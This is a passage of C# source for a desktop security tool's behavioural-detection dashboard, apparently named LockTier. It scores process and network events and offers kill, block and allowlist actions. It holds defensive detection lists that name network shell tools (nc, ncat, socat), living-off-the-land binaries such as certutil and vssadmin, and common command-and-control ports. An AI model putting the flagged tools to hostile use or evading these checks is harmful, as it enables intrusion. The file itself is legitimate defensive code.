// SPDX-License-Identifier: GPL-3.0-or-later
using System.Collections.Concurrent;
using System.Collections.ObjectModel;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Text.Json;
using System.Text.RegularExpressions;
using Avalonia.Threading;
using CommunityToolkit.Mvvm.ComponentModel;
using CommunityToolkit.Mvvm.Input;
using LockTier.Contracts;
using LockTier.Contracts.Neural;
using LockTier.Presentation;
using LockTier.Presentation.Scanning;

namespace LockTier.UI.Avalonia;

public sealed record NeuralFindingRow(
    DateTimeOffset TimestampUtc,
    string EntityId,
    string AppFamily,
    string Family,
    float RiskScore,
    bool HighConfidence,
    IReadOnlyList<string> Concepts,
    string ConceptsSummary,
    string Detail,
    string? FilePath = null,
    bool EdgeVerified = false,
    string? EdgeJudgeVersion = null,
    string? AppPath = null,
    int? ProcessId = null,
    string Surface = "process_spawn",
    bool WasBlocked = false,
    DateTimeOffset? ProcessStartTimeUtc = null,
    string? RecordedProcessName = null)
{
    public string DateTimeLabel => TimestampUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string SeverityLabel => HighConfidence ? "HIGH CONF" : "ADVISORY";
    public string ActionStatusLabel => WasBlocked ? "BLOCKED" : "ALERTED (OBSERVE)";
    public bool IsBlockedAction => WasBlocked;
    public bool IsObserveAlert => !WasBlocked;
    public string SpecialistTag => IsTextAgentSurface(Surface) ? "text_agent" : "endpoint_net";
    public string ScoreText => $"{Math.Round(RiskScore * 100.0):0}%";
    public string ScoreBadge => EdgeVerified
        ? $"{ScoreText} · {ActionStatusLabel} · EDGE"
        : $"{ScoreText} · {ActionStatusLabel}";
    public bool CanKillProcess => ProcessId is > 4 && !LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(AppPath, ProcessId.Value)
                                  && !LockTier.Core.Protection.ProtectedProcesses.IsCriticalSystemProcess(AppFamily, AppPath);
    public string KillProcessButtonText => ProcessId is > 0 ? $"Kill Process (PID {ProcessId})" : "Kill Process";
    public bool CanBlockOutbound => !string.IsNullOrWhiteSpace(AppPath)
                                    && !LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(AppPath, ProcessId ?? 0)
                                    && !LockTier.Core.Protection.ProtectedProcesses.IsCriticalSystemProcess(AppFamily, AppPath);
    public bool CanDeepScan => !string.IsNullOrWhiteSpace(FilePath ?? AppPath);
    public bool CanAllowScriptSha256 => IsAllowableScriptPath(FilePath);

    internal static bool IsAllowableScriptPath(string? path)
    {
        if (string.IsNullOrWhiteSpace(path))
        {
            return false;
        }

        var ext = Path.GetExtension(path.Trim());
        return ext.Equals(".ps1", StringComparison.OrdinalIgnoreCase) ||
               ext.Equals(".bat", StringComparison.OrdinalIgnoreCase) ||
               ext.Equals(".cmd", StringComparison.OrdinalIgnoreCase) ||
               ext.Equals(".sh", StringComparison.OrdinalIgnoreCase) ||
               ext.Equals(".py", StringComparison.OrdinalIgnoreCase);
    }

    private static bool IsTextAgentSurface(string? surface) =>
        surface is not null &&
        (surface.Equals("mcp_agent_tool", StringComparison.OrdinalIgnoreCase) ||
         surface.Equals("clipboard_event", StringComparison.OrdinalIgnoreCase) ||
         surface.Equals("gateway_dlp", StringComparison.OrdinalIgnoreCase) ||
         surface.Equals("agent_command", StringComparison.OrdinalIgnoreCase));
    public string VerificationSourceText => EdgeVerified
        ? $"Hybrid Edge Neural Judge ({EdgeJudgeVersion ?? "guard.opendkg.org"} · zero-PII embeddings)"
        : "Local Stage-1 CPU ONNX (100% on-device)";
    public bool IsAdvisory => !HighConfidence;
    public bool HasFilePath => !string.IsNullOrWhiteSpace(FilePath);
    public bool HasAppPath => !string.IsNullOrWhiteSpace(AppPath);
    public string FolderPath => ResolveFolderPath(AppPath ?? FilePath);
    public string ProcessContextText => HasAppPath
        ? (ProcessId is > 0 ? $"{AppPath} (PID {ProcessId})" : AppPath!)
        : (ProcessId is > 0 ? $"PID {ProcessId} (path unavailable)" : "—");

    private static string ResolveFolderPath(string? path)
    {
        if (string.IsNullOrWhiteSpace(path))
        {
            return "—";
        }

        var trimmed = path.Trim().TrimEnd('\\', '/');
        var lastSep = trimmed.LastIndexOfAny(['\\', '/']);
        if (lastSep > 0)
        {
            return trimmed[..lastSep];
        }

        return trimmed.Length > 0 ? trimmed : "—";
    }
}

public sealed record NeuralScoredEventRow(
    DateTimeOffset TimestampUtc,
    string EntityId,
    string SurfaceLabel,
    string AppFamily,
    string VerdictLabel,
    bool IsClear,
    bool IsAdvisory,
    bool HighConfidence,
    float RiskScore,
    float LatencyMs,
    string Detail)
{
    public string TimeLabel => TimestampUtc.ToLocalTime().ToString("HH:mm:ss", CultureInfo.InvariantCulture);
    public string DateTimeLabel => TimestampUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string ScoreText => $"{Math.Round(RiskScore * 100.0):0.0}%";
    public string LatencyText => LatencyMs > 0f ? $"{LatencyMs:0.0} ms" : "< 1 ms";
    public string VerdictBadge => $"{ScoreText} · {VerdictLabel}";
    public bool CanAllowScriptSha256 => LockTierNeuralDashboardPageViewModel.TryExtractScriptFilePath(Detail) is not null;
}

public sealed record NeuralTrackedEntityRow(
    string EntityId,
    string AppFamily,
    int EventsCount,
    string LastSurfaceLabel,
    float MaxRiskScore,
    bool HasAlert,
    DateTimeOffset LastSeenUtc,
    string? AppPath = null)
{
    public string LastSeenLabel => LastSeenUtc.ToLocalTime().ToString("HH:mm:ss", CultureInfo.InvariantCulture);
    public string LastSeenDateTimeLabel => LastSeenUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string EventsCountText => $"{EventsCount:N0} event{(EventsCount == 1 ? string.Empty : "s")}";
    public string MaxScoreText => $"{Math.Round(MaxRiskScore * 100.0):0.0}%";
    public string StatusLabel => HasAlert ? "ALERTED" : "CLEAR";
    public string StatusBadge => $"{MaxScoreText} · {StatusLabel}";
    public bool IsClear => !HasAlert;
    public bool HasAppPath => !string.IsNullOrWhiteSpace(AppPath);
    public bool CanAllowScriptSha256 => NeuralFindingRow.IsAllowableScriptPath(AppPath);
    public string FolderPath => ResolveFolderPath(AppPath);
    public string SubtitleSummaryText => HasAppPath
        ? $"{LastSurfaceLabel} · {FolderPath}"
        : $"Last surface: {LastSurfaceLabel}";

    private static string ResolveFolderPath(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return "—";
        }

        var trimmed = appPath.Trim().TrimEnd('\\', '/');
        var lastSep = trimmed.LastIndexOfAny(['\\', '/']);
        if (lastSep > 0)
        {
            return trimmed[..lastSep];
        }

        return trimmed.Length > 0 ? trimmed : "—";
    }
}

/// <summary>
/// Dedicated LockTier Neural Dashboard:
/// real-time local CPU behavioral AI engine (<c>locktier-neurald</c>), ECDSA P-256 signed model
/// updates from <c>guard.opendkg.org</c>, live detections + inspector, and local benign allowlist.
/// Enterprise builds attach MDM governance and OCSF v1.1 SIEM formatting via <see cref="EnterpriseOcsfFormatter"/>.
/// </summary>
public sealed partial class LockTierNeuralDashboardPageViewModel : PageViewModel, IActivatablePage, IDisposable
{
    internal readonly record struct ObservedProcessIdentity(
        int ProcessId,
        DateTimeOffset? StartTimeUtc,
        string NormalizedProcessName);

    private readonly IUserInteraction _ui;
    private readonly NeuralGuardSettingsStore _settingsStore;
    private readonly LocalQuarantineStore _quarantine = new();
    private readonly NeuralGuardClient _client;
    private static readonly JsonSerializerOptions IndentedJson = new() { WriteIndented = true };
    private static readonly Regex LocalFilePathRx = new(
        @"(?<path>(?:[A-Za-z]:\\[^\r\n""'<>|]+?\.(?:exe|dll|ps1|bat|cmd|vbs|js|msi|scr|sh|py))|(?:""/(?:Users|home|tmp|private/tmp|var/tmp|var/folders|private/var/folders|opt)/[^\r\n""'<>|]+?\.(?:ps1|sh|py|bin|elf|app|dmg|pkg)"")|(?:/(?:Users|home|tmp|private/tmp|var/tmp|var/folders|private/var/folders|opt)/[^\s""'<>|]+?\.(?:ps1|sh|py|bin|elf|app|dmg|pkg)))",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        TimeSpan.FromMilliseconds(100));
    private static readonly HashSet<string> ScriptInterpreterBinaries = new(StringComparer.OrdinalIgnoreCase)
    {
        "powershell", "powershell.exe", "pwsh", "pwsh.exe",
        "cmd", "cmd.exe", "bash", "sh", "zsh", "dash",
        "python", "python.exe", "python3", "python3.exe", "pythonw", "pythonw.exe",
        "wscript", "wscript.exe", "cscript", "cscript.exe", "mshta", "mshta.exe",
    };
    private bool _initializing;
    private volatile bool _disposed;
    private string _activeModelVersion = "1.1.0";
    private Func<NeuralFindingRow, string, string>? _enterpriseOcsfFormatter;
    private Func<bool>? _enterpriseOcsfLicenseCheck;
    private static readonly System.Net.Http.HttpClient SiemWebhookHttp = new(new System.Net.Http.SocketsHttpHandler
    {
        AllowAutoRedirect = false,
        UseProxy = false,
        ConnectTimeout = TimeSpan.FromSeconds(3),
        PooledConnectionLifetime = TimeSpan.FromMinutes(2),
    }, disposeHandler: true)
    {
        Timeout = TimeSpan.FromSeconds(5),
    };
    private readonly ConcurrentDictionary<string, DateTimeOffset> _observedFlows = new(StringComparer.OrdinalIgnoreCase);
    private readonly Dictionary<string, DateTimeOffset> _recentFindingDedupe = new(StringComparer.OrdinalIgnoreCase);
    private readonly Dictionary<string, NeuralTrackedEntityRow> _trackedEntityMap = new(StringComparer.OrdinalIgnoreCase);
    // Strictly UI-local app-path & PID identity map for Findings and Tracked Entities display (never sent to neurald or cloud).
    private readonly ConcurrentDictionary<string, string> _entityAppPaths = new(StringComparer.OrdinalIgnoreCase);
    private readonly ConcurrentDictionary<string, ObservedProcessIdentity> _entityProcessIdentities = new(StringComparer.OrdinalIgnoreCase);
    private readonly ConcurrentDictionary<string, DateTimeOffset> _autoBlockCooldowns = new(StringComparer.OrdinalIgnoreCase);
    private readonly ConcurrentDictionary<string, DateTimeOffset> _advisoryCorroborationCooldowns = new(StringComparer.OrdinalIgnoreCase);
    private readonly SemaphoreSlim _advisoryCorroborationGate = new(1, 1);
    private readonly CancellationTokenSource _advisoryCorroborationCts = new();
    private DeepFileScannerEngine? _advisoryDeepScanner;
    private readonly object _advisoryScannerSync = new();
    internal Func<string, DeepScanOptions, CancellationToken, Task<DeepScanResult>>? AdvisoryDeepScanOverrideForTests { get; set; }
    private static readonly HashSet<string> KnownLockTierDaemonProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "locktier", "locktierd", "locktier.desktop", "locktier.service", "locktier.cli",
        "locktier-neurald", "locktier.mcpserver", "locktier.mcpguard", "locktier-privacy-shield",
        "locktier-agent-guard", "locktier-dns-proxy", "locktier-mcp-server",
        "locktier.setup", "locktier-setup", "membridged", "membridge-mcp",
    };

    internal static bool IsKnownLockTierProcessName(string? processName)
    {
        if (string.IsNullOrWhiteSpace(processName))
        {
            return false;
        }

        var trimmed = processName.Trim();
        if (trimmed.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
        {
            trimmed = trimmed[..^4];
        }

        return KnownLockTierDaemonProcessNames.Contains(trimmed);
    }
    private static readonly ConcurrentDictionary<string, bool> AuthenticodeCache = new(StringComparer.OrdinalIgnoreCase);
    private static readonly ConcurrentDictionary<string, Lazy<Task<bool>>> AuthenticodeInFlight = new(StringComparer.OrdinalIgnoreCase);
    internal static Func<string, bool>? SignatureVerifierForTests { get; set; }
    internal static Func<string, Task<bool>>? AsyncSignatureVerifierForTests { get; set; }
    internal static void ClearAuthenticodeCacheForTests()
    {
        AuthenticodeCache.Clear();
        AuthenticodeInFlight.Clear();
    }
    private readonly ConcurrentQueue<(NormalizedBehaviorEvent Ev, NeuralScoreResult Score, DateTimeOffset NowUtc)> _pendingScoredEvents = new();
    private int _scoredFlushScheduled;
    private const int MaxRecentScoredEvents = 100;
    private const int MaxTrackedEntitiesDisplayed = 64;
    private long _localEventsScored;
    private long _lastHealthEventsScored;
    private int _lastHealthTrackedEntities;
    private DateTimeOffset _lastLiveHealthRefreshUtc = DateTimeOffset.MinValue;
    private DateTimeOffset _lastFindingHealthRefreshUtc = DateTimeOffset.MinValue;

    private static readonly HashSet<string> BrowserProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "safari", "arc", "zen",
        "waterfox", "librewolf", "thorium", "chromium", "msedgewebview2", "webview2", "guardian",
    };

    private static readonly HashSet<string> TrustedP2pAndMediaProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "qbittorrent", "transmission", "transmission-qt", "transmission-gtk", "transmission-daemon",
        "deluge", "deluged", "deluge-gtk", "utorrent", "bittorrent", "aria2c", "rtorrent",
        "vuze", "biglybt", "nicotine", "slskd", "syncthing", "resilio-sync", "rslsync",
        "ipfs", "kubo", "obs64", "obs", "vlc", "mpv", "plex", "plexmediaserver",
        "jellyfin", "embyserver", "kodi", "spotify", "discord", "zoom", "teams", "steam", "tor",
    };

    private static readonly HashSet<string> AiAgentProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "openchamber", "opencode", "claude", "claude-code", "codex", "codex-cli", "copilot",
        "gemini", "cline", "zcode", "hermes", "openclaw", "ollama", "lmstudio", "antigravity",
        "language_server", "language_server_windows_x64", "language_server_linux_x64",
        "language_server_macos_arm64", "language_server_macos_x64",
        "t3-code", "devin", "devin-desktop",
    };

    private static readonly HashSet<string> IdeAndDevProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "code", "cursor", "windsurf", "rider", "devenv", "idea64", "pycharm64", "webstorm64",
        "goland64", "clion64", "dotnet", "node", "python", "python3", "py", "git", "git-remote-https",
        "cargo", "rustc", "go", "gopls", "rust-analyzer", "pyright-langserver",
        "typescript-language-server", "omnisharp", "java", "javaw", "docker", "com.docker.backend",
        "podman", "wsl", "ssh", "gh", "npm", "pnpm", "bun", "uv", "pip", "conda", "clang",
        "msbuild", "warp",
    };

    private static readonly string[] InstalledUserSpaceAiRoots =
    [
        @"\AppData\Local\Programs\antigravity\",
        "/AppData/Local/Programs/antigravity/",
        @"\AppData\Local\Programs\Devin\",
        "/AppData/Local/Programs/Devin/",
        @"\AppData\Local\Programs\T3 Code\",
        "/AppData/Local/Programs/T3 Code/",
    ];

    private static readonly string[] InstalledUserSpaceIdeRoots =
    [
        @"\AppData\Local\Programs\cursor\",
        "/AppData/Local/Programs/cursor/",
        @"\AppData\Local\Programs\Microsoft VS Code\",
        "/AppData/Local/Programs/Microsoft VS Code/",
        @"\AppData\Local\Programs\Windsurf\",
        "/AppData/Local/Programs/Windsurf/",
    ];

    private static readonly string[] RecognizedUserInstallRoots =
    [
        @"\AppData\Local\Programs\",
        "/AppData/Local/Programs/",
        @"\Vivaldi\Application\",
        "/Vivaldi/Application/",
        @"\Discord\",
        "/Discord/",
        @"\Google\Chrome\Application\",
        "/Google/Chrome/Application/",
        @"\BraveSoftware\",
        "/BraveSoftware/",
        @"\Spotify\",
        "/Spotify/",
        @"\Zoom\",
        "/Zoom/",
        @"\Telegram Desktop\",
        "/Telegram Desktop/",
        @"\JetBrains\Toolbox\",
        "/JetBrains/Toolbox/",
        "/.local/bin/",
        "/.cargo/bin/",
        "/scoop/apps/",
        @"\scoop\apps\",
    ];

    private static bool IsInstalledUserSpaceAiRoot(string? appPath) =>
        !string.IsNullOrWhiteSpace(appPath) &&
        !IsTempOrDownloadsStagingPath(appPath) &&
        InstalledUserSpaceAiRoots.Any(root => appPath.Contains(root, StringComparison.OrdinalIgnoreCase));

    private static bool IsInstalledUserSpaceIdeRoot(string? appPath) =>
        !string.IsNullOrWhiteSpace(appPath) &&
        !IsTempOrDownloadsStagingPath(appPath) &&
        InstalledUserSpaceIdeRoots.Any(root => appPath.Contains(root, StringComparison.OrdinalIgnoreCase));

    internal static bool IsRecognizedUserInstallRoot(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath) || IsTempOrDownloadsStagingPath(appPath))
        {
            return false;
        }

        var path = appPath.Trim();
        if (path.StartsWith("~/Applications/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("~/.local/bin/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("~/.cargo/bin/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("~/scoop/apps/", StringComparison.OrdinalIgnoreCase) ||
            (path.StartsWith("/Users/", StringComparison.OrdinalIgnoreCase) &&
             path.Contains("/Applications/", StringComparison.OrdinalIgnoreCase)))
        {
            return true;
        }

        return RecognizedUserInstallRoots.Any(root => path.Contains(root, StringComparison.OrdinalIgnoreCase));
    }

    private static readonly HashSet<string> LolbinProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "powershell", "pwsh", "cmd", "wscript", "cscript", "mshta", "rundll32", "regsvr32",
        "certutil", "bitsadmin", "msiexec", "wmic", "schtasks", "curl", "wget", "bash", "sh",
        "zsh", "nc", "ncat", "socat", "pythonw", "vssadmin", "wbadmin", "bcdedit",
    };

    private static readonly HashSet<int> HighRiskC2Ports = [4444, 1337, 31337, 6667, 9001, 9050, 9222];

    public LockTierNeuralDashboardPageViewModel(IUserInteraction ui)
        : this(ui, new NeuralGuardSettingsStore())
    {
    }

    internal LockTierNeuralDashboardPageViewModel(IUserInteraction ui, NeuralGuardSettingsStore settingsStore)
        : base("Neural Dashboard", "Local behavioral AI shield — detects stealth threats privately on your CPU", "\uE950")
    {
        _ui = ui ?? throw new ArgumentNullException(nameof(ui));
        _settingsStore = settingsStore ?? throw new ArgumentNullException(nameof(settingsStore));
        _client = new NeuralGuardClient(_settingsStore);
        _client.FindingRaised += OnFindingRaised;
        _client.EventScored += OnEventScored;
        Initialize();
    }

    public NeuralGuardClient Client => _client;

    /// <summary>
    /// Feeds newly observed outbound network flows from the live OS monitor into LockTier Neural's
    /// bounded background queue (zero disk I/O, 5-minute per-flow deduplication, no-op when OFF).
    /// </summary>
    public void ObserveConnections(IEnumerable<ConnectionRow>? connections)
    {
        if (_disposed || !NeuralEnabled || (!EndpointNetEnabled && !IsMdmEnforced) || !_client.IsRunning || connections is null)
        {
            return;
        }

        var now = DateTimeOffset.UtcNow;
        if (_observedFlows.Count >= 512)
        {
            PruneObservedFlows(now);
        }

        const int MaxEnqueuesPerTick = 8;
        const int MaxEnqueuesPerAppPerTick = 2;
        var enqueued = 0;
        Dictionary<string, int>? perAppEnqueued = null;
        foreach (var row in connections)
        {
            if (enqueued >= MaxEnqueuesPerTick)
            {
                break;
            }

            if (row is null)
            {
                continue;
            }

            if (row.Source?.Direction == LockTier.Contracts.Monitoring.ConnectionDirection.Inbound)
            {
                continue;
            }

            var rawEndpoint = row.RemoteEndpoint;
            if (string.IsNullOrWhiteSpace(rawEndpoint) || rawEndpoint.Length > 256)
            {
                continue;
            }

            if (!TryParseObservedEndpoint(rawEndpoint, out var host, out var port, out var isLocalOrPrivate))
            {
                continue;
            }

            var remoteHost = row.Source?.RemoteHost;
            if (!string.IsNullOrWhiteSpace(remoteHost) &&
                TryParseObservedEndpoint(remoteHost, out var resolvedHost, out var resolvedPort, out var resolvedPrivate) &&
                !IPAddress.TryParse(resolvedHost, out _))
            {
                host = resolvedHost;
                if (port == 0 && resolvedPort > 0)
                {
                    port = resolvedPort;
                }

                isLocalOrPrivate = isLocalOrPrivate || resolvedPrivate;
            }

            // Skip Windows kernel unowned / closing TIME_WAIT sockets (PID 0) unless touching a
            // high-risk C2 port — they have no owning process and otherwise flood Tracked Entities
            // with noisy "system · unowned (pid 0)" entries.
            var isKernelUnownedOrTimeWait =
                row.ProcessId <= 0 ||
                string.Equals(row.State, "TimeWait", StringComparison.OrdinalIgnoreCase) ||
                string.Equals(row.State, "TIME_WAIT", StringComparison.OrdinalIgnoreCase);
            if (isKernelUnownedOrTimeWait && !HighRiskC2Ports.Contains(port))
            {
                continue;
            }

            var appName = SanitizeObservedLabel(row.AppDisplayName, 128);
            if (appName.Length == 0)
            {
                appName = "unknown";
            }

            // Cap per-app enqueues per poll tick so socket-heavy P2P apps (e.g. qBittorrent)
            // cannot starve other applications out of _observedFlows or the neural queue.
            var normalizedApp = NormalizeProcessFamily(appName);
            if (perAppEnqueued is not null &&
                perAppEnqueued.TryGetValue(normalizedApp, out var appEnqueued) &&
                appEnqueued >= MaxEnqueuesPerAppPerTick)
            {
                continue;
            }

            var appPath = row.Source?.AppPath ?? string.Empty;
            if (LockTier.Core.Protection.ProtectedProcesses.IsOwnLockTierBinary(appPath, row.ProcessId))
            {
                continue;
            }

            if ((port == 80 || port == 443) && LocalThreatHeuristics.IsFirstPartyOpenDkgDomain(host))
            {
                continue;
            }

            var key = $"{appName}|{host}:{port}";
            if (_observedFlows.TryGetValue(key, out var until) && until > now)
            {
                continue;
            }

            _observedFlows[key] = now.AddMinutes(10);
            if (_observedFlows.Count > 512)
            {
                PruneObservedFlows(now);
            }

            // Reuse monitor-supplied Valid signature status as an instant cache-hit fast path;
            // otherwise defer enqueue on Authenticode/catalog/codesign cache miss for staging or
            // user-writable binaries so first-seen signed binaries are not falsely flagged as unsigned.
            var preVerifiedSignature = string.Equals(row.Source?.SignatureStatus, "Valid", StringComparison.OrdinalIgnoreCase);
            if (!preVerifiedSignature &&
                NeedsSignatureVerification(normalizedApp, appPath) &&
                !TryGetCachedAuthenticodeSignature(appPath, out _))
            {
                perAppEnqueued ??= new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
                perAppEnqueued[normalizedApp] = perAppEnqueued.TryGetValue(normalizedApp, out var pendingCount) ? pendingCount + 1 : 1;
                enqueued++;
                _ = VerifySignatureAndEnqueueNetworkFlowAsync(
                    appName,
                    appPath,
                    row.ProcessId,
                    host,
                    port,
                    isLocalOrPrivate);
                continue;
            }

            var ev = BuildObservedNetworkFlowEvent(
                appName,
                appPath,
                host,
                port,
                isLocalOrPrivate,
                knownSignatureValid: preVerifiedSignature ? true : null);
            RecordObservedEntityMetadata(ev.EntityId, appPath, row.ProcessId, normalizedApp);

            if (_client.TryEnqueue(ev))
            {
                perAppEnqueued ??= new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
                perAppEnqueued[normalizedApp] = perAppEnqueued.TryGetValue(normalizedApp, out var count) ? count + 1 : 1;
                enqueued++;
            }
        }

        if (enqueued > 0 && now - _lastLiveHealthRefreshUtc >= TimeSpan.FromSeconds(15))
        {
            _lastLiveHealthRefreshUtc = now;
            _ = RefreshHealthAsync();
        }
    }

    internal static ObservedProcessIdentity TryCaptureProcessIdentity(int processId, string? fallbackProcessName)
    {
        var fallbackNorm = NormalizeProcessFamily(fallbackProcessName ?? string.Empty);
        if (processId <= 0)
        {
            return new ObservedProcessIdentity(processId, null, fallbackNorm);
        }

        try
        {
            using var proc = Process.GetProcessById(processId);
            DateTimeOffset? startUtc = null;
            try
            {
                startUtc = new DateTimeOffset(proc.StartTime.ToUniversalTime(), TimeSpan.Zero);
            }
            catch
            {
            }

            var liveNorm = NormalizeProcessFamily(proc.ProcessName);
            return new ObservedProcessIdentity(
                processId,
                startUtc,
                string.IsNullOrWhiteSpace(liveNorm) ? fallbackNorm : liveNorm);
        }
        catch
        {
            return new ObservedProcessIdentity(processId, null, fallbackNorm);
        }
    }

    private void RecordObservedEntityMetadata(string entityId, string? appPath, int processId, string? processName = null)
    {
        if (_entityAppPaths is not null && !string.IsNullOrWhiteSpace(appPath))
        {
            if (_entityAppPaths.Count >= 512)
            {
                _entityAppPaths.Clear();
            }

            _entityAppPaths[entityId] = appPath.Trim();
        }

        if (_entityProcessIdentities is not null && processId > 0)
        {
            if (_entityProcessIdentities.Count >= 512)
            {
                _entityProcessIdentities.Clear();
            }

            _entityProcessIdentities[$"{entityId}#{processId}"] = TryCaptureProcessIdentity(processId, processName);
        }
    }

    internal ObservedProcessIdentity? TryResolveObservedProcessIdentity(string entityId)
    {
        if (_entityProcessIdentities is null || string.IsNullOrWhiteSpace(entityId))
        {
            return null;
        }

        // Exact match when entityId encodes its PID (e.g. proc:{app}:{pid})
        var lastColon = entityId.LastIndexOf(':');
        if (lastColon > 0 &&
            int.TryParse(entityId[(lastColon + 1)..], NumberStyles.Integer, CultureInfo.InvariantCulture, out var encodedPid) &&
            encodedPid > 0 &&
            _entityProcessIdentities.TryGetValue($"{entityId}#{encodedPid}", out var exactIdentity) &&
            exactIdentity.ProcessId > 0)
        {
            return exactIdentity;
        }

        // Direct legacy key lookup (used by unit tests injecting single-entity metadata)
        if (_entityProcessIdentities.TryGetValue(entityId, out var directIdentity) &&
            directIdentity.ProcessId > 0)
        {
            return directIdentity;
        }

        // For shared keys like net:{app}, only return an identity when a single unique PID is recorded;
        // if multiple concurrent PIDs share net:{app}, do not guess which instance to kill.
        var prefix = entityId + "#";
        ObservedProcessIdentity? singleMatch = null;
        foreach (var kv in _entityProcessIdentities)
        {
            if (!kv.Key.StartsWith(prefix, StringComparison.OrdinalIgnoreCase) || kv.Value.ProcessId <= 0)
            {
                continue;
            }

            if (singleMatch is null)
            {
                singleMatch = kv.Value;
            }
            else if (singleMatch.Value.ProcessId != kv.Value.ProcessId)
            {
                return null;
            }
        }

        return singleMatch;
    }

    internal bool TryConsumeAutoBlockCooldown(string appPath, DateTimeOffset nowUtc)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return false;
        }

        var key = appPath.Trim();
        if (_autoBlockCooldowns.TryGetValue(key, out var suppressedUntil) && suppressedUntil > nowUtc)
        {
            return false;
        }

        if (_autoBlockCooldowns.Count > 256)
        {
            foreach (var kv in _autoBlockCooldowns)
            {
                if (kv.Value <= nowUtc)
                {
                    _autoBlockCooldowns.TryRemove(kv.Key, out _);
                }
            }
        }

        _autoBlockCooldowns[key] = nowUtc.AddMinutes(5);
        return true;
    }

    private async Task VerifySignatureAndEnqueueNetworkFlowAsync(
        string appName,
        string appPath,
        int processId,
        string host,
        int port,
        bool isLocalOrPrivate)
    {
        try
        {
            var isSigned = await VerifyAndCacheAuthenticodeSignatureAsync(appPath).ConfigureAwait(false);
            if (_disposed || !NeuralEnabled || (!EndpointNetEnabled && !IsMdmEnforced) || !_client.IsRunning)
            {
                return;
            }

            var ev = BuildObservedNetworkFlowEvent(
                appName,
                appPath,
                host,
                port,
                isLocalOrPrivate,
                knownSignatureValid: isSigned);
            RecordObservedEntityMetadata(ev.EntityId, appPath, processId, ev.AppFamily);
            _ = _client.TryEnqueue(ev);
        }
        catch
        {
            // Non-fatal background verification.
        }
    }

    internal static bool IsTempOrDownloadsStagingPath(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return false;
        }

        var path = appPath.Trim();
        if (path.Contains("/tmp/.mount_", StringComparison.Ordinal) ||
            path.Contains(@"\tmp\.mount_", StringComparison.OrdinalIgnoreCase))
        {
            return !LocalThreatHeuristics.IsVerifiedLinuxAppImageMount(path);
        }

        return path.Contains(@"\Temp\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/Temp/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains(@"\Tmp\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/Tmp/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains(@"\Downloads\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains(@"\Users\Public\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains(@"\Windows\Tasks\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/Windows/Tasks/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains(@"\INetCache\", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/INetCache/", StringComparison.OrdinalIgnoreCase) ||
               (path.Contains("/var/folders/", StringComparison.OrdinalIgnoreCase) &&
                path.Contains("/T/", StringComparison.Ordinal)) ||
               path.Contains("/tmp/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/var/tmp/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/dev/shm/", StringComparison.OrdinalIgnoreCase) ||
               path.Contains("/Downloads/", StringComparison.OrdinalIgnoreCase);
    }

    internal static bool IsSystemDirectoryPath(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return false;
        }

        var path = appPath.Trim();
        if (IsTempOrDownloadsStagingPath(path))
        {
            return false;
        }

        if (path.Contains(@"\Windows\Temp\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/Windows/Temp/", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Windows\Tasks\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/Windows/Tasks/", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Windows\Tracing\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/Windows/Tracing/", StringComparison.OrdinalIgnoreCase))
        {
            return false;
        }

        return path.Contains(@"\Windows\", StringComparison.OrdinalIgnoreCase) ||
               path.StartsWith("/System/", StringComparison.OrdinalIgnoreCase) ||
               path.StartsWith("/usr/", StringComparison.OrdinalIgnoreCase) ||
               path.StartsWith("/bin/", StringComparison.OrdinalIgnoreCase) ||
               path.StartsWith("/sbin/", StringComparison.OrdinalIgnoreCase);
    }

    internal static bool IsUserWritableAppPath(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return false;
        }

        var path = appPath.Trim();
        if (path.Contains(@"\Windows\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Program Files\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Program Files (x86)\", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/Applications/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/System/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/usr/", StringComparison.OrdinalIgnoreCase) ||
